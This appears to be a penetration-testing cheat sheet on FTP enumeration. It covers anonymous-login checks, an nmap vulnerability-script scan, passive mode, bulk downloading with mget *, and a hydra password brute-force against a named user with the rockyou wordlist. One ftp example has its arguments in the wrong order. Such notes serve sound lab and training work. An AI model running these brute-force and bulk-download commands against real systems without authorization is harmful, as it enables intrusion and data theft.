

#### Key Actions

```
- Check for Anonymous login
- Check for FTP Version
- Scan with predefined nmap vul scripts
- Check for Anonymous login if allowed
- Brute Force to get access if username is available
- Grab All files
```


**Check for Anonymous login**

Provide blank for password while making FTP connection
```
ftp 21 10.11.1.111
```

**Check for FTP Version** 
>(ProFTPD, VSFTPD etc..) Version might be old and vulnerable for which public exploit might exist

**Scan with predefined nmap vul scripts**
```
nmap --script ftp-anon,ftp-bounce,ftp-libopie,ftp-proftpd-backdoor,ftp-vsftpd-backdoor,ftp-vuln-cve2010-4221,tftp-enum -p 21 10.11.1.111
```

**Check for Anonymous login if allowed** 
>ftp 192.60.4.3 - Provide blank for password while making FTP connection

**Passive Mode**

At times connection gets hang, in this situation we can use passive mode

Ex: On entering ls, it just hangs. I switch to passive mode, and it worked
```
ftp> ls
ftp> passive
Passive mode on.
ftp> ls
227 Entering Passive Mode (10,10,10,240,208,31).
125 Data connection already open; Transfer starting.
02-19-21  03:06PM               103106 10.1.1.414.6453.pdf
02-19-21  03:06PM               656029 28475-linux-stack-based-buffer-overflows.pdf
02-19-21  12:55PM              1802642 BHUSA09-McDonald-WindowsHeap-PAPER.pdf
02-19-21  03:06PM              1018160 ExploitingSoftware-Ch07.pdf
08-08-20  01:18PM               219091 notes1.pdf
08-08-20  01:34PM               279445 notes2.pdf
08-08-20  01:41PM                  105 README.txt
02-19-21  03:06PM              1301120 RHUL-MA-2009-06.pdf
```
**Grab All files**
```
ftp> bin
ftp> prompt off
ftp> mget *
```

**(Need Username) Brute Force to get access**

```
hydra -l steph -P /usr/share/wordlists/rockyou.txt 10.1.1.68 -t 4 ftp
```

**Common FTP Commands**

```
send # Send single file
put # Send one file.
mput # Send multiple files.
mget # Get multiple files.
get # Get file from the remote computer.
ls # list 
mget * # Download everything
dir -a #List all files

binary = Switches to binary transfer mode.
ascii = Switch to ASCII transfer mode
```

